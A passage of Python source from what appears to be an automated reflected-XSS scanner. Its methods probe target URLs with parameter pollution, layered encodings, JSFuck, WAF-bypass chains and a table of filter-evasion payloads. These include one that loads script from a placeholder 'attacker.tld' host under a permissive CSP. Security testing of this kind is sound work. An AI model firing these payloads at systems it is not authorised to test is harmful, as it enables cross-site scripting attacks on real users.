                _log.debug("    [+] CSP gadget chain executed (%s)",
                           _g["gadget"])
            return True
        return False

    def _try_hpp(self, req, url, method, params, data, param,
                 is_body, bases, context):
        """Phase 193/196: HTTP Parameter Pollution attempt (dalfox --hpp).

        The parameter is duplicated -- first occurrence keeps its benign
        baseline value, second carries the marked payload.  Confirmation is
        the standard ``verify_semantic`` on the response, so nothing here
        changes verdict semantics: this only ADDS a request shape the
        ladder never tried.  Both positions (Phase 196): query parameters
        duplicate as a list of pairs; form-encoded bodies duplicate as a
        raw urlencoded string with an explicit ``application/x-www-form-
        urlencoded`` Content-Type (a dict cannot carry duplicate keys).
        JSON carriers are skipped -- duplicate-key semantics there belong
        to the pre-encode machinery.  Capped at two payloads per
        (url, param).
        Returns True when a finding was added.
        """
        tried = getattr(self, "_hpp_tried", None)
        if tried is None:
            tried = set()
            self._hpp_tried = tried
        key = (url, param)
        if key in tried:
            return False
        tried.add(key)
        if is_body and self.json_body is not None:
            return False
        self.coverage.touch_layer(
            url, "L2_hpp", method,
            detail=f"param='{param}' duplicated: first occurrence benign, "
                   f"second carries the payload")
        for base in bases[:2]:
            self._check_cancel()
            payload = base.get("payload") if isinstance(base, dict) else None
            if not payload:
                continue
            token = "xssv_" + secrets.token_hex(4)
            marked = verifier.mark(payload, token)
            if marked == payload:
                continue          # nothing stampable -> no attributable proof
            if is_body:
                # Phase 196: form-body duplication -- a dict cannot carry
                # duplicate keys, so the body goes out as a raw urlencoded
                # string with an explicit Content-Type.
                from urllib.parse import urlencode
                body_pairs = [(k, v) for k, v in (data or {}).items()
                              if k != param]
                body_pairs.append((param, "xsssafe"))
                body_pairs.append((param, marked))
                try:
                    resp = req.request(
                        method, url, params=params, data=urlencode(body_pairs),
                        headers={"Content-Type":
                                 "application/x-www-form-urlencoded"})
                    self._bump()
                    self.coverage.record_request(url, method)
                except Exception:
                    continue
            else:
                pairs = [(k, v) for k, v in (params or {}).items()
                         if k != param]
                pairs.append((param, "xsssafe"))
                pairs.append((param, marked))
                try:
                    resp = req.request(method, url, params=pairs, data=data)
                    self._bump()
                    self.coverage.record_request(url, method)
                except Exception:
                    continue
            if resp is None or token not in (resp.text or ""):
                continue
            try:
                nv = verifier.verify_semantic(
                    resp.text or "", token,
                    response_headers=dict(getattr(resp, "headers", None)
                                          or {}))
            except Exception:
                continue
            if not nv.get("confirmed"):
                continue
            _cls, _conf, _det = _grade_evidence(
                None, "high",
                ("HPP: the parameter was sent twice (first occurrence "
                 "benign, second the payload) and the payload-carrying "
                 "occurrence is what the application rendered -- a filter "
                 "inspecting only the first occurrence was bypassed"),
                model_judged=True)
            self._add(Finding(**{
                "url": url, "method": method, "param": param,
                "type": "reflected",
                "context": nv.get("context") or context,
                "payload": marked,
                "transform": ["hpp"],
                "severity": "high",
                "confidence": _conf,
                "detail": _det,
                "evidence_class": _cls,
                "headless": None,
                # the position the payload actually went out in: a body probe
                # recorded as "query" makes the PoC reproduce the wrong place
                "param_in": "body" if is_body else "query",
                "proof": _proof(resp, method, param, marked),
            }))
            self.coverage.record_finding(url, method)
            if self.verbose:
                _log.debug("    [+] HPP confirmed (%s)", param)
            return True
        return False

    def _try_position_shift(self, req, url, method, params, data, param,
                            is_body, bases, context, waf_info,
                            transform_priority):
        """Phase 33: re-fire top payloads in the OTHER parameter location."""
        self.coverage.touch_layer(
            url, "L2_position_shift", method,
            detail=f"param='{param}' re-fired in "
                   f"{'query' if is_body else 'body'}")
        for base in bases[:3]:
            if self._try_payload(req, url, method, params, data, param,
                                 not is_body, base["payload"], context,
                                 waf_info, max_transforms_override=4,
                                 transform_priority=transform_priority):
                self.coverage.record_param(url, param,
                                           in_body=not is_body,
                                           method=method, confirmed=True)
                self.coverage.record_finding(url, method)
                break


    def _try_encoded_reflection(self, req, url, method, params, data,
                                param, is_body, context, chains=None):
        """Phase 263: bounded fallback for markup endpoints that decode
        nested encodings before reflecting.

        Tries decode stacks that do not advertise a WAF and are not covered
        by ``_DEFAULT_TRANSFORMS``: fullwidth punctuation (token-preserving
        NFKC), triple URL encoding (plus the client's own encoding = four
        decodes on the wire), selective HTML-entity encoding of the
        decoder-relevant characters, Base64-of-URL-encoded payload and plain
        Base64.  Confirmation still uses ``verify_semantic`` +
        ``payload_survived``.  ``chains`` lets a caller run one chain only
        (Phase 267: fullwidth retry even when the sandwich profile called
        the encoder solid -- stripped ASCII angles + NFKC conversion is the
        one encoder shape that profile misses).
        """
        self.coverage.touch_layer(
            url, "L1_reflected", method,
            detail=f"param='{param}' encoded-reflection fallback")
        for chain_name in (chains or ("fullwidth_angles",
                           "fullwidth_markup", "triple_url_encode",
                           "html_entity_selective", "b64_url_encode",
                           "b64_encode", "double_url_encode",
                           "b64x2_encode")):
            self._check_cancel()
            token = "xssv_" + secrets.token_hex(4)
            marked = verifier.mark("<svg onload=alert(1)>", token)
            if token not in marked:
                continue
            if chain_name == "fullwidth_angles":
                # Phase 267: only angle brackets are fullwidth; '=' quotes
                # and parens stay ASCII (XSSMaze unicode-level2: ASCII
                # angles stripped, NFKC converts fullwidth angles back).
                variant = marked.replace("<", "\uff1c").replace(">", "\uff1e")
            elif chain_name == "fullwidth_markup":
                variant = _fullwidth_markup(marked)
            elif chain_name == "triple_url_encode":
                variant = urllib.parse.quote(
                    urllib.parse.quote(
                        urllib.parse.quote(marked, safe=""), safe=""),
                    safe="")
            elif chain_name == "html_entity_selective":
                variant = (marked.replace("&", "&amp;")
                           .replace("<", "&lt;").replace(">", "&gt;")
                           .replace('"', "&quot;").replace("'", "&#39;"))
            elif chain_name == "b64_url_encode":
                one = urllib.parse.quote(marked, safe="")
                variant = base64.b64encode(one.encode("utf-8")).decode("ascii")
            elif chain_name == "double_url_encode":
                variant = urllib.parse.quote(
                    urllib.parse.quote(marked, safe=""), safe="")
            elif chain_name == "b64x2_encode":
                one = base64.b64encode(marked.encode("utf-8")).decode("ascii")
                variant = base64.b64encode(one.encode("utf-8")).decode("ascii")
            else:
                variant = base64.b64encode(
                    marked.encode("utf-8")).decode("ascii")
            # No literal-token guard here: base64 hides the token until the
            # app decodes it, and fullwidth/URL/entity variants keep the token
            # recoverable; `verify_semantic` still requires it in the response.
            self.coverage.record_param(url, param, in_body=is_body,
                                       method=method,
                                       payload_class=context,
                                       payloads_sent=1)
            probe = self._set_param(params, data, param, variant, is_body)
            try:
                resp = req.request(method, url, params=probe["params"],
                                   data=probe["data"])
                self._bump()
                self.coverage.record_request(url, method)
            except Exception:
                continue
            w = wafmod.detect(resp)
            if w["waf"]:
                with self._lock:
                    if not self.waf_name:
                        self.waf_name = w["waf"]
            if w["blocked"] and w["reason"]:
                continue
            resp_text = resp.text or ""
            if token not in resp_text:
                continue
            v = verifier.verify_semantic(
                resp_text, token, response_headers=dict(resp.headers))
            if not v["confirmed"]:
                continue
            if not verifier.payload_survived(resp_text, variant):
                continue
            self._record(req, url, method, param, is_body, "reflected",
                         context, variant, [chain_name], v, resp, token)
            return True
        return False

    def _try_event_attr_fallbacks(self, req, url, method, params, data, param,
                                  is_body, context):
        """Phase 266: bounded bare event-attribute injection fallback.

        For a reflection sitting inside an open tag (for example
        ``<div REFLECTION>`` after the server strips ``<``/``>``), try a
        short fixed set of event attributes.  One template is a single-pass
        denylist rejoin: ``ononclickclick`` becomes ``onclick`` after one
        ``onclick`` substring is removed; in that case the survival gate
        accepts the exact rejoined attribute that actually appeared in the
        response instead of the pre-filter input.
        """
        self.coverage.touch_layer(
            url, "L1_reflected", method,
            detail=f"param='{param}' bare event-attribute fallback")
        for template, expected_template in _EVENT_ATTR_FALLBACKS:
            self._check_cancel()
            token = "xssv_" + secrets.token_hex(4)
            marked = verifier.mark(template, token)
            expected = (verifier.mark(expected_template, token)
                        if expected_template else marked)
            if token not in marked or token not in expected:
                continue
            self.coverage.record_param(url, param, in_body=is_body,
                                       method=method,
                                       payload_class=context,
                                       payloads_sent=1)
            probe = self._set_param(params, data, param, marked, is_body)
            send_params, send_data = self._skip_filtered(
                probe["params"], probe["data"])
            try:
                resp = req.request(method, url, params=send_params,
                                   data=send_data)
                self._bump()
                self.coverage.record_request(url, method)
            except Exception:
                continue
            w = wafmod.detect(resp)
            if w["waf"]:
                with self._lock:
                    if not self.waf_name:
                        self.waf_name = w["waf"]
            if w["blocked"] and w["reason"]:
                continue
            resp_text = resp.text or ""
            if token not in resp_text:
                continue
            v = verifier.verify_semantic(
                resp_text, token, response_headers=dict(resp.headers))
            if not v["confirmed"]:
                continue
            survived = verifier.payload_survived(resp_text, marked)
            transforms = []
            if (not survived and expected != marked
                    and verifier.payload_survived(resp_text, expected)):
                survived = True
                transforms = ["denylist_rejoin"]
            if not survived:
                continue
            self._record(req, url, method, param, is_body, "reflected",
                         context, marked, transforms, v, resp, token)
            return True
        return False

    def _try_unterminated_tag(self, req, url, method, params, data, param,
                              is_body, context):
        """Phase 264: bounded fallback for single-pass tag-stripping filters.

        A filter like ``re.sub(r"<[^>]+>", "", value)`` only removes complete
        tags.  An unterminated tag ending in whitespace keeps the event
        handler's JS valid, and the markup that follows the reflection point
        supplies the closing ``>``.  Confirmation still goes through the
        semantic verifier and payload-survival gate, so an endpoint that
        HTML-escapes the value rejects the probe.
        """
        self.coverage.touch_layer(
            url, "L1_reflected", method,
            detail=f"param='{param}' unterminated-tag fallback")
        for template in _UNTERMINATED_TAG_PAYLOADS:
            self._check_cancel()
            token = "xssv_" + secrets.token_hex(4)
            marked = verifier.mark(template, token)
            if token not in marked:
                continue
            variant = marked
            self.coverage.record_param(url, param, in_body=is_body,
                                       method=method,
                                       payload_class=context,
                                       payloads_sent=1)
            probe = self._set_param(params, data, param, variant, is_body)
            try:
                resp = req.request(method, url, params=probe["params"],
                                   data=probe["data"])
                self._bump()
                self.coverage.record_request(url, method)
            except Exception:
                continue
            w = wafmod.detect(resp)
            if w["waf"]:
                with self._lock:
                    if not self.waf_name:
                        self.waf_name = w["waf"]
            if w["blocked"] and w["reason"]:
                continue
            resp_text = resp.text or ""
            if token not in resp_text:
                continue
            v = verifier.verify_semantic(
                resp_text, token, response_headers=dict(resp.headers))
            if not v["confirmed"]:
                continue
            if not verifier.payload_survived(resp_text, variant):
                continue
            self._record(req, url, method, param, is_body, "reflected",
                         context, variant, ["unterminated_tag"], v, resp,
                         token)
            return True
        return False

    def _try_quote_free_js(self, req, url, method, params, data, param,
                           is_body, context):
        """Phase 262: bounded quote-free retry for JS reflection contexts.

        Targets that escape or strip ``'``/``"`` break the normal
        ``alert('token')`` stamp even when the payload itself is executable.
        Retry the small fixed set from ``_QUOTE_FREE_JS_FALLBACKS`` with
        ``alert(/token/)`` -- a valid JS regex literal with no quotes -- and
        confirm through the same semantic + payload-survival gates.
        """
        fallbacks = _QUOTE_FREE_JS_FALLBACKS.get(context)
        if not fallbacks:
            return False
        self.coverage.touch_layer(
            url, "L1_reflected", method,
            detail=f"param='{param}' quote-free JS stamp retry")
        for payload in fallbacks:
            self._check_cancel()
            token = "xssv_" + secrets.token_hex(4)
            variant = verifier.mark(payload, token, style="regex")
            if token not in variant:
                continue
            self.coverage.record_param(url, param, in_body=is_body,
                                       method=method,
                                       payload_class=context,
                                       payloads_sent=1)
            probe = self._set_param(params, data, param, variant, is_body)
            try:
                resp = req.request(method, url, params=probe["params"],
                                   data=probe["data"])
                self._bump()
                self.coverage.record_request(url, method)
            except Exception:
                continue
            w = wafmod.detect(resp)
            if w["waf"]:
                with self._lock:
                    if not self.waf_name:
                        self.waf_name = w["waf"]
            if w["blocked"] and w["reason"]:
                continue
            resp_text = resp.text or ""
            if token not in resp_text:
                continue
            v = verifier.verify_semantic(
                resp_text, token, response_headers=dict(resp.headers))
            if not v["confirmed"]:
                continue
            if not verifier.payload_survived(resp_text, variant):
                continue
            self._record(req, url, method, param, is_body, "reflected",
                         context, variant, ["quote_free_stamp"], v, resp,
                         token)
            return True
        return False

    # Phase 267: fixed-shape fallbacks for filter families that destroy the
    # standard marked payload (case filters, quote/paren stripping, comment
    # and iframe/attribute escapes, entity-only handlers, prefix windows,
    # wildcard-CSP external scripts).  Each case goes through the same
    # verify_semantic + payload_survived gates as the main ladder; an
    # endpoint that merely echoes the bytes without an executable context
    # never confirms.
    _FILTER_BYPASS_CASES = {
        "html_element": (
            ("uppercase_tag",
             "<IMG SRC=x ONERROR=alert('{T}')>", None, "plain"),
            ("script_throw_alert",
             "<script>onerror=alert;throw {T}</script>", None, "plain"),
            ("attr_breakout_script",
             "'><svg><script>alert('{T}')</script></svg>", None, "plain"),
            ("uppercase_entity_alert",
             "<IMG SRC=X ONERROR=&#97;&#108;&#101;&#114;&#116;('{TU}')>",
             None, "upper_token"),
            ("swapcase_alert",
             "<IMG SRC=X ONERROR=ALERT('{TU}')>", "__swapcase__",
             "swapcase"),
            ("digit_prefix_script",
             "0000000000<script>alert('{T}')</script>", None, "plain"),
            ("inspection_pad",
             "a" * 120 + "<svg onload=alert('{T}')>", None, "plain"),
            ("null_prefix_script",
             "\x00<script>alert('{T}')</script>", None, "plain"),
            ("srcdoc_entity_alert",
             '<iframe srcdoc="<img src=x on&#101;rror=alert(\'{T}\')>">',
             None, "plain"),
            ("jsonp_quote_free",
             "alert`{T}`//", None, "plain"),
        ),
        "url_href": (
            ("iframe_close_breakout",
             '"></iframe><svg onload=alert(\'{T}\')>', None, "plain"),
            ("attr_breakout_script",
             "'><svg><script>alert('{T}')</script></svg>", None, "plain"),
            ("nested_js_uri_alert",
             "javajavascript:script:alert`{T}`",
             "javascript:alert`{T}`", "plain"),
            ("nested_js_uri_rejoin_alert",
             "javajavascript:script:alalertert`{T}`",
             "javascript:alert`{T}`", "plain"),
        ),
        "html_comment": (
            ("html5_comment_close",
             "--!><script>alert('{T}')</script>", None, "plain"),
        ),
    }

    def _try_js_mime_jsonp(self, req, url, method, params, data, param,
                           is_body):
        """Phase 267: JSONP responses served as JS accept a danger-call
        callback even when surrounding JS expression syntax makes the HTML
        context profiler mark the marker escaped."""
        self.coverage.touch_layer(
            url, "L1_reflected", method,
            detail=f"param='{param}' JSONP danger-call fallback")
        for label, tmpl in (
            ("jsonp_tagged_alert", "alert`{T}`//"),
            ("jsonp_paren_alert", "alert('{T}')//"),
        ):
            token = "xssv_" + secrets.token_hex(4)
            variant = tmpl.replace("{T}", token)
            probe = self._set_param(params, data, param, variant, is_body)
            try:
                r = req.request(method, url, params=probe["params"],
                                data=probe["data"])
                self._bump()
                self.coverage.record_request(url, method)
            except Exception:
                continue
            text = r.text or ""
            if token not in text:
                continue
            try:
                v = verifier.verify_semantic(
                    text, token, response_headers=dict(r.headers))
            except Exception:
                continue
            if not v.get("confirmed") or v.get("context") != "js_response":
                continue
            if not verifier.payload_survived(text, variant):
                continue
            self._record(req, url, method, param, is_body, "reflected",
                         "js_response", variant, [label], v, r, token)
            return True
        return False

    def _try_filter_bypass_fallbacks(self, req, url, method, params, data,
                                     param, is_body, context):
        cases = self._FILTER_BYPASS_CASES.get(context) or ()
        if not cases:
            return False
        self.coverage.touch_layer(
            url, "L1_reflected", method,
            detail=f"param='{param}' filter-shape fallback ({context})")
        for label, tmpl, expected_tmpl, mode in cases:
            self._check_cancel()
            token = "xssv_" + secrets.token_hex(4)
            if mode == "upper_token":
                token = "XSSV_" + secrets.token_hex(4).upper()
                variant = tmpl.replace("{TU}", token).replace("{T}", token)
                expected = variant
            elif mode == "swapcase":
                variant = tmpl.replace("{TU}", token.upper()).replace("{T}", token)
                expected = variant.swapcase()
            else:
                variant = tmpl.replace("{T}", token)
                expected = (variant if expected_tmpl is None
                            else expected_tmpl.replace("{T}", token))
            if not variant:
                continue
            self.coverage.record_param(url, param, in_body=is_body,
                                       method=method, payload_class=context,
                                       payloads_sent=1)
            probe = self._set_param(params, data, param, variant, is_body)
            try:
                resp = req.request(method, url, params=probe["params"],
                                   data=probe["data"])
                self._bump()
                self.coverage.record_request(url, method)
            except Exception:
                continue
            w = wafmod.detect(resp)
            if w["waf"]:
                with self._lock:
                    if not self.waf_name:
                        self.waf_name = w["waf"]
            if w["blocked"] and w["reason"]:
                continue
            resp_text = resp.text or ""
            if token not in resp_text:
                continue
            v = verifier.verify_semantic(
                resp_text, token, response_headers=dict(resp.headers))
            if not v.get("confirmed"):
                continue
            if not verifier.payload_survived(resp_text, expected):
                continue
            self._record(req, url, method, param, is_body, "reflected",
                         v.get("context") or context, variant, [label],
                         v, resp, token)
            return True
        return False

    def _try_csp_external_script(self, req, url, method, params, data, param,
                                 is_body, context):
        """Phase 267/268: CSP external-script inclusion.

        ``script-src *`` allows ``<script src=//attacker/x.js>``; Phase 268
        adds ``script-src 'self'`` (XSSMaze nonce-level3), where the payload
        must break out of a quoted attribute and load a same-origin script
        URL.  ``verifier._external_script_allowed`` require the URL to be
        allowed by every enforcing CSP; relative src values are resolved
        against ``url`` for the ``'self'`` comparison.  The finding states
        the static CSP allowance -- whether a usable same-origin JS gadget /
        upload exists is a separate exploitation step, not claimed here.
        """
        token = "xssv_" + secrets.token_hex(4)
        if context == "html_element":
            variants = (
                ("csp_external_script_wildcard",
                 f"<script src=//attacker.tld/{token}.js></script>"),
                ("csp_self_external_script",
                 f"<script src=/{token}.js></script>"),
            )
        else:
            variants = (
                ("csp_self_attr_dq_breakout",
                 f'"><script src="/{token}.js"></script>'),
                ("csp_self_attr_sq_breakout",
                 f"'><script src='/{token}.js'></script>"),
                ("csp_wildcard_attr_dq_breakout",
                 f'"><script src=//attacker.tld/{token}.js></script>'),
                ("csp_wildcard_attr_sq_breakout",
                 f"'><script src=//attacker.tld/{token}.js></script>"),
            )
        for label, variant in variants:
            self._check_cancel()
            probe = self._set_param(params, data, param, variant, is_body)
            try:
                resp = req.request(method, url, params=probe["params"],
                                   data=probe["data"])
                self._bump()
                self.coverage.record_request(url, method)
            except Exception:
                continue
            resp_text = resp.text or ""
            if token not in resp_text:
                continue
            v = verifier.verify_semantic(
                resp_text, token, response_headers=dict(resp.headers),
                response_url=url)
            if (not v.get("confirmed")
                    or v.get("context") != "external_script"):
                continue
            if not verifier.payload_survived(resp_text, variant):
                continue
            self.coverage.touch_layer(
                url, "L1_csp_external_script", method,
                detail=f"param='{param}' {label}")
            self._record(req, url, method, param, is_body, "reflected",
                         "external_script", variant, [label], v, resp,
                         token)
            return True
        return False

    def _try_prefix_window_payload(self, req, url, method, params, data,
                                   param, is_body, context):
        """Phase 267: 10-digit prefix shifts a payload out of a first-N-char
        entity-encoding window (XSSMaze encodingedge-level4)."""
        token = "xssv_" + secrets.token_hex(4)
        variant = "0000000000<script>alert('" + token + "')</script>"
        probe = self._set_param(params, data, param, variant, is_body)
        try:
            resp = req.request(method, url, params=probe["params"],
                               data=probe["data"])
            self._bump()
            self.coverage.record_request(url, method)
        except Exception:
            return False
        resp_text = resp.text or ""
        if token not in resp_text:
            return False
        v = verifier.verify_semantic(
            resp_text, token, response_headers=dict(resp.headers))
        if not v.get("confirmed"):
            return False
        if not verifier.payload_survived(resp_text, variant):
            return False
        self._record(req, url, method, param, is_body, "reflected",
                     context, variant, ["digit_prefix_window"], v, resp,
                     token)
        return True

    def _try_letter_stripped_js(self, req, url, method, params, data, param,
                                is_body):
        """Phase 268: ASCII-letter stripping before a bare <script> echo.

        The plain marker loses its letters, so the normal reflection gate
        never runs.  Probe with a digit-only token first (letters cannot
        survive the filter, digits can); if that lands inside script_block,
        send a letter-free JSFuck payload that calls
        ``alert(<same numeric token>)`` and verify structurally.  Using a
        dedicated digit probe avoids depending on how many digits happened to
        be in the random alphanumeric marker (the 2026-12-26 full run hit the
        ~2% low-digit case and missed jf-xss-level1).
        """
        token = str(secrets.randbelow(900000000) + 100000000)
        self.coverage.record_param(url, param, in_body=is_body,
                                   method=method, payload_class="script_block",
                                   payloads_sent=1)
        probe = self._set_param(params, data, param, token, is_body)
        try:
            presp = req.request(method, url, params=probe["params"],
                                data=probe["data"])
            self._bump()
            self.coverage.record_request(url, method)
        except Exception:
            return False
        probe_text = presp.text or ""
        if token not in probe_text:
            return False
        try:
            sel = ctx.analyze_all(probe_text, token)
        except Exception:
            return False
        if sel.get("context") != "script_block":
            return False
        self.coverage.touch_layer(
            url, "L1_reflected", method,
            detail=f"param='{param}' letter-stripped JSFuck fallback")
        variant = _letter_free_alert_js(token)
        self.coverage.record_param(url, param, in_body=is_body,
                                   method=method, payload_class="script_block",
                                   payloads_sent=1)
        probe = self._set_param(params, data, param, variant, is_body)
        try:
            resp = req.request(method, url, params=probe["params"],
                               data=probe["data"])
            self._bump()
            self.coverage.record_request(url, method)
        except Exception:
            return False
        resp_text = resp.text or ""
        if token not in resp_text:
            return False
        v = verifier.verify_semantic(
            resp_text, token, response_headers=dict(resp.headers))
        if not v.get("confirmed"):
            return False
        if not verifier.payload_survived(resp_text, variant):
            return False
        self._record(req, url, method, param, is_body, "reflected",
                     v.get("context") or "script_block", variant,
                     ["letter_stripped_jsfuck"], v, resp, token)
        return True

    def _try_hpp_first_wins(self, req, url, method, params, data, param,
                            is_body, bases, context):
        """Phase 267: duplicate query parameter with the PAYLOAD FIRST and a
        clean value LAST.  Only runs when the entry URL itself repeats the
        parameter (``?query=safe&query=a``); a backend that displays the
        first occurrence while its filter checks the last is bypassed.
        """
        if is_body or self.json_body is not None:
            return False
        from urllib.parse import parse_qsl, urlparse
        orig_pairs = getattr(self, "_entry_url_pairs", None)
        if orig_pairs is None:
            orig_pairs = parse_qsl(urlparse(url).query,
                                   keep_blank_values=True)
        orig_pairs = list(orig_pairs)
        if sum(1 for k, _ in orig_pairs if k == param) < 2:
            return False
        tried = getattr(self, "_hpp_fw_tried", None)
        if tried is None:
            tried = set()
            self._hpp_fw_tried = tried
        key = (url, param)
        if key in tried:
            return False
        tried.add(key)
        self.coverage.touch_layer(
            url, "L2_hpp", method,
            detail=f"param='{param}' duplicated in entry URL: payload first, "
                   f"clean last")
        for base in bases[:2]:
            payload = base.get("payload") if isinstance(base, dict) else None
            if not payload:
                continue
            token = "xssv_" + secrets.token_hex(4)
            marked = verifier.mark(payload, token)
            if marked == payload:
                continue
            pairs = []
            injected = False
            for k, v in orig_pairs:
                if k == param:
                    if not injected:
                        pairs.append((k, marked))
                        injected = True
                    else:
                        pairs.append((k, "a"))
                else:
                    pairs.append((k, v))
            try:
                resp = req.request(method, url, params=pairs, data=data)
                self._bump()
                self.coverage.record_request(url, method)
            except Exception:
                continue
            resp_text = resp.text or ""
            if token not in resp_text:
                continue
            v = verifier.verify_semantic(
                resp_text, token, response_headers=dict(resp.headers))
            if not v.get("confirmed"):
                continue
            if not verifier.payload_survived(resp_text, marked):
                continue
            self._record(req, url, method, param, is_body, "reflected",
                         context, marked, ["hpp_first_wins"], v, resp,
                         token)
            return True
        return False

    def _try_payload(self, req, url, method, params, data, param, is_body,
                     payload, context, waf_info, max_transforms_override=None,
                     transform_priority=None):
        token = "xssv_" + secrets.token_hex(4)
        marked = verifier.mark(payload, token)

        # Phase 27-1: allow the caller to override max_transforms (used when
        # the marker is HTML-encoded -- no point trying 12 transform chains
        # on a reflection that will be escaped anyway).
        effective_max_transforms = max_transforms_override or self.max_transforms

        # Build the variant list.  We combine three sources, in order:
        #   1. The static _DEFAULT_TRANSFORMS list (backwards-compatible,
        #      covers the classic WAF-evasion combos).
        #   2. Context-aware mutations from ctx_mutation.mutate_for_context
        #      (Phase 13b -- picks mutations that actually help in THIS
        #      reflection context, e.g. script_close_tag only in script
        #      contexts, attr_quote_break only in attribute contexts).
        #   3. Multi-encoding chains from multi_encode.all_chain_variants
        #      (Phase 13c -- double-URL + HTML entity + JS unicode chains
        #      that survive deep decode stacks).
        #
        # Each variant is (transform_chain, variant_payload).  We cap the
        # total at effective_max_transforms to bound request count.
        variants: list[tuple[list[str], str]] = []

        # Source 1: static transforms (always included).
        for tset in _DEFAULT_TRANSFORMS[:effective_max_transforms]:
            variant = marked
            for t in tset:
                variant = transform.apply(t, variant)
            variants.append((tset, variant))

        # Source 2: context-aware mutations (Phase 13b).
        # Only add if we have budget left and the context is recognized.
        if len(variants) < effective_max_transforms:
            try:
                ctx_variants = ctx_mut.mutate_for_context(
                    marked, context,
                    max_variants=max(4, effective_max_transforms - len(variants)))
                for chain, variant in ctx_variants:
                    if len(variants) >= effective_max_transforms:
                        break
                    # Skip duplicates (same payload already in list).
                    if not any(v == variant for _, v in variants):
                        variants.append((chain, variant))
            except Exception as e:
                if self.verbose:
                    _log.debug(f"    [!] ctx_mutation error: {e}")

        # Source 3: multi-encoding chains (Phase 13c).
        # Only add if we have budget left AND a WAF was detected (these
        # chains are most useful when a WAF is decoding specific encodings).
        waf_name = waf_info.get("waf") if waf_info else None
        if len(variants) < effective_max_transforms and (waf_name or self.waf_name):
            try:
                target_waf = waf_name or self.waf_name
                me_variants = me_mod.all_chain_variants(
                    marked, context, target_waf,
                    max_variants=max(2, effective_max_transforms - len(variants)))
                for name, steps, variant in me_variants:
                    if len(variants) >= effective_max_transforms:
                        break
                    if not any(v == variant for _, v in variants):
                        variants.append(([f"me:{name}"], variant))
            except Exception as e:
                if self.verbose:
                    _log.debug(f"    [!] multi_encode error: {e}")

        # Source 4: WAF-specific bypass chains (Phase 29-2).
        # These are tested COMBINATIONS of transforms + base payloads that
        # defeat real-world WAFs (Cloudflare, AWS, ModSecurity, etc.).
        # Only injected when a WAF was detected -- otherwise the generic
        # chains from Source 1 already cover the common cases.
        if len(variants) < effective_max_transforms and (waf_name or self.waf_name):
            try:
                target_waf = waf_name or self.waf_name
                waf_chains = bypass_mod.chains_for_waf(target_waf)
                for _waf, base, chain, _why in waf_chains:
                    if len(variants) >= effective_max_transforms:
                        break
                    # Apply the chain to the MARKED payload (so we can
                    # still verify execution via the token).  This lets
                    # the WAF-specific base payloads benefit from the
                    # verifier's semantic confirmation.
                    try:
                        variant = bypass_mod.apply_chain(
                            verifier.mark(base, token), chain)
                    except Exception:
                        variant = base
                    if not any(v == variant for _, v in variants):
                        variants.append(([f"bp:{target_waf}"], variant))
            except Exception as e:
                if self.verbose:
                    _log.debug(f"    [!] bypass_chain error: {e}")

        # Phase 31: profile-driven transform prioritization.  Stable sort:
        # variants with equal priority keep their original order, so the
        # scan only changes behavior when the reflection profile actually
        # observed character stripping/encoding.
        if transform_priority:
            rank = {name: i for i, name in enumerate(transform_priority)}
            default = len(rank)

            def _prio(tset):
                return min((rank.get(t, default) for t in tset),
                           default=default)

            variants.sort(key=lambda vt: _prio(vt[0]))

        # Try each variant.
        truncated_seen = False
        for tset, variant in variants:
            # Phase 157: skip a variant whose token the transform chain
            # destroyed.  ``verify_semantic`` matches the token with a plain
            # ``str.find``, so such a variant can never be confirmed -- it is
            # a request that can only ever return "not confirmed".
            #
            # Measured statically over the whole corpus (12 transform sets x
            # 1074 payloads): 7218 of 12888 variants (56%) are dead this way
            # (dom_clobber is worst: 11% survive).  Same bug family as
            # Phase 156 in scan_stored.  Verdict-neutral by construction: a
            # variant that cannot confirm can neither create an FN nor an FP.
            if token not in variant:
                continue
            probe = self._set_param(params, data, param, variant, is_body)
            try:
                resp = req.request(method, url, params=probe["params"],
                                   data=probe["data"])
                self._bump()
            except Exception:
                continue
            w = wafmod.detect(resp)
            if w["waf"]:
                with self._lock:
                    if not self.waf_name:
                        self.waf_name = w["waf"]
            if w["blocked"] and w["reason"]:
                continue  # blocked; try next transform
            resp_text = resp.text or ""
            # Phase 261: detect a reflection sliced by a server-side length
            # limit (e.g. query value truncated to 30 chars).  The full
            # token falls past the cut, but the payload's leading prefix is
            # visibly reflected -- without this signal every normal marked
            # variant looks like "not reflected" and the param is abandoned.
            if not truncated_seen and token not in resp_text:
                for _n in (24, 16, 12):
                    if len(variant) > _n and variant[:_n] in resp_text:
                        truncated_seen = True
                        break
            v = verifier.verify_semantic(resp.text, token,
                                         response_headers=dict(resp.headers))
            if v["confirmed"]:
                # Phase 165: the token survived -- but did the PAYLOAD?  A
                # filter that rewrites the dangerous part while leaving the
                # token byte-identical (alert( -> blocked(, or stripping a
                # `data:text/html,` prefix) passes verify_semantic and proves
                # nothing: the shipped PoC then cannot reproduce, and a human
                # replaying it sees the neutered result.  Keep looking for a
                # variant that does survive instead of reporting one that does
                # not.  Measured on benchmark neg-filter-03/05.
                if not verifier.payload_survived(resp.text, variant):
                    continue
                self._record(req, url, method, param, is_body, "reflected",
                             context, variant, tset, v, resp, token)
                return True
        # Phase 261: a 30-char truncation leaves no room for the normal
        # 13-char token (`<svg/onload=alert('xssv_xxxxxxxx')>` is 35 chars).
        # Fire one compact 30-char payload with an 8-char token; the target
        # reflects it whole, so semantic + survival confirmation still apply.
        if truncated_seen:
            compact_token = "xssv_" + secrets.token_hex(2)[:3]
            compact_payload = f"<svg/onload=alert('{compact_token}')>"
            if len(compact_payload) <= 30:
                probe = self._set_param(
                    params, data, param, compact_payload, is_body)
                try:
                    resp = req.request(method, url, params=probe["params"],
                                       data=probe["data"])
                    self._bump()
                except Exception:
                    resp = None
                if resp is not None:
                    w = wafmod.detect(resp)
                    if w["waf"]:
                        with self._lock:
                            if not self.waf_name:
                                self.waf_name = w["waf"]
                    if not (w["blocked"] and w["reason"]):
                        v = verifier.verify_semantic(
                            resp.text, compact_token,
                            response_headers=dict(resp.headers))
                        if v["confirmed"] and verifier.payload_survived(
                                resp.text, compact_payload):
                            self._record(
                                req, url, method, param, is_body, "reflected",
                                context, compact_payload, [], v, resp,
                                compact_token)
                            return True
        # Phase 166: nothing confirmed with the plain stamp.  A keyword filter
        # rewrites a LITERAL callable while letting the concatenated form
        # through, so the payloads that survive are exactly the ones the old
        # marker could not carry -- the target was structurally unprovable
        # (measured: benchmark filter_keywords rewrites
        # alert|prompt|confirm|eval|function|setTimeout|setInterval|fetch|
        # XMLHttpRequest followed by "(" AND strips <script> and on*= tags).
